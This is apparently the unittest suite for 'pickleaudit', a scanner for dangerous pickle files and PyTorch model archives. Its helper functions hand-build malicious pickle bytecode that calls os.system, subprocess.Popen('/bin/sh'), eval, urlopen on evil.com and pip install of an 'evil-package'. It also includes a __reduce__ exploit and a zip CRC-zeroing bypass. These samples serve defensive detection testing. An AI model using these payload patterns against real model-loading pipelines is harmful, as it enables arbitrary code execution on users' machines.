#!/usr/bin/env python3
"""Tests for pickleaudit."""

import io
import json
import os
import pickle
import struct
import subprocess
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
from pickleaudit import (
    PickleScanner,
    Finding,
    is_pickle_data,
    scan_file,
    scan_directory,
)


# ── Helper: Create pickle bytes ──────────────────────────────────────

def make_safe_pickle() -> bytes:
    """Create a safe data-only pickle."""
    return pickle.dumps({
        "name": "test",
        "version": 1,
        "data": [1, 2, 3],
        "nested": {"a": True, "b": None},
    })


def make_malicious_pickle_os_system() -> bytes:
    """Create a pickle that calls os.system."""
    # Manually construct pickle bytecode for os.system("echo pwned")
    # Protocol 2:
    return (
        b"\x80\x02"  # PROTO 2
        b"cos\nsystem\n"  # GLOBAL 'os' 'system'
        b"(X\x0b\x00\x00\x00echo pwned"  # MARK + SHORT_BINUNICODE 'echo pwned'
        b"tR."  # TUPLE + REDUCE + STOP
    )


def make_malicious_pickle_subprocess() -> bytes:
    """Create a pickle that calls subprocess.Popen."""
    return (
        b"\x80\x02"
        b"csubprocess\nPopen\n"
        b"(X\x07\x00\x00\x00/bin/sh"
        b"tR."
    )


def make_malicious_pickle_eval() -> bytes:
    """Create a pickle that calls builtins.eval."""
    return (
        b"\x80\x02"
        b"cbuiltins\neval\n"
        b"(X\x12\x00\x00\x00__import__('os')"
        b"tR."
    )


def make_malicious_pickle_network() -> bytes:
    """Create a pickle with network access."""
    return (
        b"\x80\x02"
        b"curllib.request\nurlopen\n"
        b"(X\x16\x00\x00\x00http://evil.com/payload"
        b"tR."
    )


def make_malicious_pickle_pip() -> bytes:
    """Create a pickle that calls pip.main."""
    return (
        b"\x80\x02"
        b"cpip\nmain\n"
        b"(]X\x07\x00\x00\x00installX\x0b\x00\x00\x00evil-package\x85"
        b"R."
    )


def make_pickle_with_reduce() -> bytes:
    """Create a pickle using __reduce__ protocol (like real exploits)."""
    class Exploit:
        def __reduce__(self):
            return (os.system, ("id",))
    return pickle.dumps(Exploit())


def make_safe_collections_pickle() -> bytes:
    """Create a pickle using safe collections types."""
    from collections import OrderedDict
    return pickle.dumps(OrderedDict([("a", 1), ("b", 2)]))


def make_pytorch_zip(inner_pickle: bytes, name: str = "archive/data.pkl") -> bytes:
    """Create a fake PyTorch model zip file."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr(name, inner_pickle)
    return buf.getvalue()


def make_pytorch_zip_zeroed_crc(inner_pickle: bytes) -> bytes:
    """Create a PyTorch zip with zeroed CRC (bypass technique)."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("archive/data.pkl", inner_pickle)

    raw = bytearray(buf.getvalue())
    # Zero CRC in local file headers (PK\x03\x04, CRC at offset +14)
    idx = 0
    while True:
        idx = raw.find(b"PK\x03\x04", idx)
        if idx < 0:
            break
        raw[idx + 14:idx + 18] = b"\x00\x00\x00\x00"
        idx += 1
    # Zero CRC in central directory entries (PK\x01\x02, CRC at offset +16)
    idx = 0
    while True:
        idx = raw.find(b"PK\x01\x02", idx)
        if idx < 0:
            break
        raw[idx + 16:idx + 20] = b"\x00\x00\x00\x00"
        idx += 1
    return bytes(raw)


# ── Tests ────────────────────────────────────────────────────────────

class TestSafePickles(unittest.TestCase):
    """Test that safe pickles are correctly identified."""

    def test_safe_dict(self):
        data = make_safe_pickle()
        scanner = PickleScanner(data)
        findings = scanner.scan()
        self.assertEqual(len(findings), 0)
        self.assertTrue(scanner.is_safe)
        self.assertEqual(scanner.max_severity, "SAFE")
        self.assertEqual(scanner.score, 100)
        self.assertEqual(scanner.grade, "A+")

    def test_safe_list(self):
        data = pickle.dumps([1, 2, 3, "hello", None, True])
        scanner = PickleScanner(data)
        findings = scanner.scan()
        self.assertEqual(len(findings), 0)
        self.assertTrue(scanner.is_safe)

    def test_safe_string(self):
        data = pickle.dumps("just a string")
        scanner = PickleScanner(data)
        findings = scanner.scan()
        self.assertEqual(len(findings), 0)

    def test_safe_nested(self):
        data = pickle.dumps({
            "config": {"key": "value"},
            "items": [1, 2, 3],
            "tuple": (1, 2),
        })
        scanner = PickleScanner(data)
        findings = scanner.scan()
        self.assertEqual(len(findings), 0)

    def test_safe_collections(self):
        data = make_safe_collections_pickle()
        scanner = PickleScanner(data)
        findings = scanner.scan()
        # OrderedDict is in safe list
        self.assertTrue(
            all(f.severity in ("INFO", "LOW") for f in findings) or len(findings) == 0
        )


class TestMaliciousPickles(unittest.TestCase):
    """Test detection of malicious pickle payloads."""

    def test_os_system(self):
        data = make_malicious_pickle_os_system()
        scanner = PickleScanner(data)
        findings = scanner.scan()
        self.assertTrue(len(findings) > 0)
        critical = [f for f in findings if f.severity == "CRITICAL"]
        self.assertTrue(len(critical) > 0)
        self.assertIn("os", critical[0].module)
        self.assertIn("system", critical[0].name)

    def test_subprocess(self):
        data = make_malicious_pickle_subprocess()
        scanner = PickleScanner(data)
        findings = scanner.scan()
        critical = [f for f in findings if f.severity == "CRITICAL"]
        self.assertTrue(len(critical) > 0)
        self.assertIn("subprocess", critical[0].module)

    def test_eval(self):
        data = make_malicious_pickle_eval()
        scanner = PickleScanner(data)
        findings = scanner.scan()
        critical = [f for f in findings if f.severity == "CRITICAL"]
        self.assertTrue(len(critical) > 0)
        self.assertIn("eval", critical[0].name)

    def test_network_access(self):
        data = make_malicious_pickle_network()
        scanner = PickleScanner(data)
        findings = scanner.scan()
        high = [f for f in findings if f.severity == "HIGH"]
        self.assertTrue(len(high) > 0)

    def test_pip_main(self):
        data = make_malicious_pickle_pip()
        scanner = PickleScanner(data)
        findings = scanner.scan()
        high = [f for f in findings if f.severity == "HIGH"]
        self.assertTrue(len(high) > 0)

    def test_reduce_protocol(self):
        """Test detection via real __reduce__ exploit."""
        data = make_pickle_with_reduce()
        scanner = PickleScanner(data)
        findings = scanner.scan()
        self.assertTrue(len(findings) > 0)
        # Should find os.system as critical
        critical = [f for f in findings if f.severity == "CRITICAL"]
        self.assertTrue(len(critical) > 0)

    def test_score_critical(self):
        data = make_malicious_pickle_os_system()
        scanner = PickleScanner(data)
        scanner.scan()
        self.assertLess(scanner.score, 80)
        # Single critical finding = -30 = 70 => grade C
        self.assertIn(scanner.grade, ("C", "D", "F"))


class TestArchiveScanning(unittest.TestCase):
    """Test scanning of zip/PyTorch archives."""

    def test_safe_pytorch_model(self):
        safe_pkl = make_safe_pickle()
        zip_data = make_pytorch_zip(safe_pkl)
        with tempfile.NamedTemporaryFile(suffix=".pt", delete=False) as f:
            f.write(zip_data)
            f.flush()
            try:
                result = scan_file(Path(f.name))
                self.assertEqual(result["severity"], "SAFE")
                self.assertEqual(result["score"], 100)
            finally:
                os.unlink(f.name)

    def test_malicious_pytorch_model(self):
        mal_pkl = make_malicious_pickle_os_system()
        zip_data = make_pytorch_zip(mal_pkl)
        with tempfile.NamedTemporaryFile(suffix=".pt", delete=False) as f:
            f.write(zip_data)
            f.flush()
            try:
                result = scan_file(Path(f.name))
                self.assertNotEqual(result["severity"], "SAFE")
                self.assertLess(result["score"], 80)
                # Should find the os.system call
                critical = [
                    fd for fd in result["findings"]
                    if fd["severity"] == "CRITICAL"
                ]
                self.assertTrue(len(critical) > 0)
            finally:
                os.unlink(f.name)

    def test_multiple_pkl_in_archive(self):
        safe_pkl = make_safe_pickle()
        mal_pkl = make_malicious_pickle_eval()
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("archive/safe.pkl", safe_pkl)
            zf.writestr("archive/evil.pkl", mal_pkl)
        with tempfile.NamedTemporaryFile(suffix=".pt", delete=False) as f:
            f.write(buf.getvalue())
            f.flush()
            try:
                result = scan_file(Path(f.name))
                # Should detect the malicious one
                critical = [
                    fd for fd in result["findings"]
                    if fd["severity"] == "CRITICAL"
                ]
                self.assertTrue(len(critical) > 0)
            finally:
                os.unlink(f.name)


class TestCRCBypass(unittest.TestCase):
    """Test detection of CRC zeroing bypass technique."""

    def test_zeroed_crc_detection(self):
        safe_pkl = make_safe_pickle()
        zip_data = make_pytorch_zip_zeroed_crc(safe_pkl)
        with tempfile.NamedTemporaryFile(suffix=".pt", delete=False) as f:
            f.write(zip_data)
            f.flush()
            try:
                result = scan_file(Path(f.name))
                # Should flag zeroed CRC
                crc_findings = [
                    fd for fd in result["findings"]
                    if "CRC" in fd["message"]
                ]
                self.assertTrue(len(crc_findings) > 0)
            finally:
                os.unlink(f.name)


class TestDirectoryScanning(unittest.TestCase):
    """Test scanning entire directories."""

    def test_scan_directory(self):
        with tempfile.TemporaryDirectory() as tmpdir:
            # Create safe pickle
            safe_path = Path(tmpdir) / "safe.pkl"
            safe_path.write_bytes(make_safe_pickle())

            # Create malicious pickle
            mal_path = Path(tmpdir) / "evil.pkl"
            mal_path.write_bytes(make_malicious_pickle_os_system())

            results = scan_directory(Path(tmpdir))
            self.assertEqual(len(results), 2)

            # One should be safe, one should not
            severities = {r["file"]: r["severity"] for r in results}
            self.assertTrue(any(s == "SAFE" for s in severities.values()))
            self.assertTrue(any(s != "SAFE" for s in severities.values()))

    def test_scan_empty_directory(self):
        with tempfile.TemporaryDirectory() as tmpdir:
            results = scan_directory(Path(tmpdir))
            self.assertEqual(len(results), 0)


class TestEdgeCases(unittest.TestCase):
    """Test edge cases and error handling."""

    def test_empty_data(self):
        scanner = PickleScanner(b"")
        findings = scanner.scan()
        # Should handle gracefully
        self.assertIsInstance(findings, list)

    def test_corrupt_pickle(self):
        scanner = PickleScanner(b"\x80\x04\xff\xff\xff")
        findings = scanner.scan()
        # Should report parse failure
        self.assertTrue(len(findings) > 0)

    def test_non_pickle_data(self):
        self.assertFalse(is_pickle_data(b"hello world"))
        self.assertFalse(is_pickle_data(b""))

    def test_pickle_detection(self):
        self.assertTrue(is_pickle_data(b"\x80\x04"))
        self.assertTrue(is_pickle_data(b"(dp0"))
        self.assertTrue(is_pickle_data(b"}q\x00"))

    def test_protocol_versions(self):
        """Test all pickle protocols."""
        for proto in range(pickle.HIGHEST_PROTOCOL + 1):
            data = pickle.dumps({"test": True}, protocol=proto)
            scanner = PickleScanner(data)
            findings = scanner.scan()
            self.assertEqual(
                len(findings), 0,
                f"False positive on protocol {proto}",
            )


class TestFindingClassification(unittest.TestCase):
    """Test that severity classifications are correct."""

    def test_critical_os_system(self):
        data = make_malicious_pickle_os_system()
        scanner = PickleScanner(data)
        scanner.scan()
        self.assertEqual(scanner.max_severity, "CRITICAL")

    def test_high_network(self):
        data = make_malicious_pickle_network()
        scanner = PickleScanner(data)
        scanner.scan()
        self.assertEqual(scanner.max_severity, "HIGH")

    def test_safe_data_only(self):
        data = make_safe_pickle()
        scanner = PickleScanner(data)
        scanner.scan()
        self.assertEqual(scanner.max_severity, "SAFE")


class TestCLI(unittest.TestCase):
    """Test command-line interface."""

    def _run(self, *args, stdin_data=None):
        cmd = [sys.executable, str(Path(__file__).parent / "pickleaudit.py")] + list(args)
        return subprocess.run(
            cmd,
            input=stdin_data,
            capture_output=True,
            text=stdin_data is None,
        )

    def test_safe_file(self):
        with tempfile.NamedTemporaryFile(suffix=".pkl", delete=False) as f:
            f.write(make_safe_pickle())
            f.flush()
            try:
                r = self._run(f.name)
                self.assertEqual(r.returncode, 0)
                self.assertIn("A+", r.stdout)
            finally:
                os.unlink(f.name)

    def test_malicious_file(self):
        with tempfile.NamedTemporaryFile(suffix=".pkl", delete=False) as f:
            f.write(make_malicious_pickle_os_system())
            f.flush()
            try:
                r = self._run(f.name)
                self.assertEqual(r.returncode, 0)
                self.assertIn("CRITICAL", r.stdout)
            finally:
                os.unlink(f.name)

    def test_check_mode_fail(self):
        with tempfile.NamedTemporaryFile(suffix=".pkl", delete=False) as f:
            f.write(make_malicious_pickle_os_system())
            f.flush()
            try:
                r = self._run("--check", f.name)
                self.assertEqual(r.returncode, 1)
            finally:
                os.unlink(f.name)

    def test_check_mode_pass(self):
        with tempfile.NamedTemporaryFile(suffix=".pkl", delete=False) as f:
            f.write(make_safe_pickle())
            f.flush()
            try:
                r = self._run("--check", f.name)
                self.assertEqual(r.returncode, 0)
            finally:
                os.unlink(f.name)

    def test_json_output(self):
        with tempfile.NamedTemporaryFile(suffix=".pkl", delete=False) as f:
            f.write(make_malicious_pickle_os_system())
            f.flush()
            try:
                r = self._run("--json", f.name)
                self.assertEqual(r.returncode, 0)
                data = json.loads(r.stdout)
                self.assertIsInstance(data, list)
                self.assertEqual(len(data), 1)
                self.assertIn("findings", data[0])
            finally:
                os.unlink(f.name)

    def test_stdin(self):
        data = make_malicious_pickle_os_system()
        r = self._run("--stdin", "--json", stdin_data=data)
        self.assertEqual(r.returncode, 0)
        output = json.loads(r.stdout.decode() if isinstance(r.stdout, bytes) else r.stdout)
        self.assertTrue(len(output) > 0)

    def test_no_args(self):
        r = self._run()
        self.assertEqual(r.returncode, 1)

    def test_version(self):
        r = self._run("--version")
        self.assertEqual(r.returncode, 0)
        self.assertIn("pickleaudit", r.stdout)

    def test_severity_filter(self):
        with tempfile.NamedTemporaryFile(suffix=".pkl", delete=False) as f:
            f.write(make_malicious_pickle_os_system())
            f.flush()
            try:
                r = self._run("--json", "--severity", "critical", f.name)
                data = json.loads(r.stdout)
                for finding in data[0]["findings"]:
                    self.assertEqual(finding["severity"], "CRITICAL")
            finally:
                os.unlink(f.name)

    def test_no_color(self):
        with tempfile.NamedTemporaryFile(suffix=".pkl", delete=False) as f:
            f.write(make_malicious_pickle_os_system())
            f.flush()
            try:
                r = self._run("--no-color", f.name)
                self.assertEqual(r.returncode, 0)
                # Should not contain ANSI escape codes
                self.assertNotIn("\033[", r.stdout)
            finally:
                os.unlink(f.name)


if __name__ == "__main__":
    unittest.main()
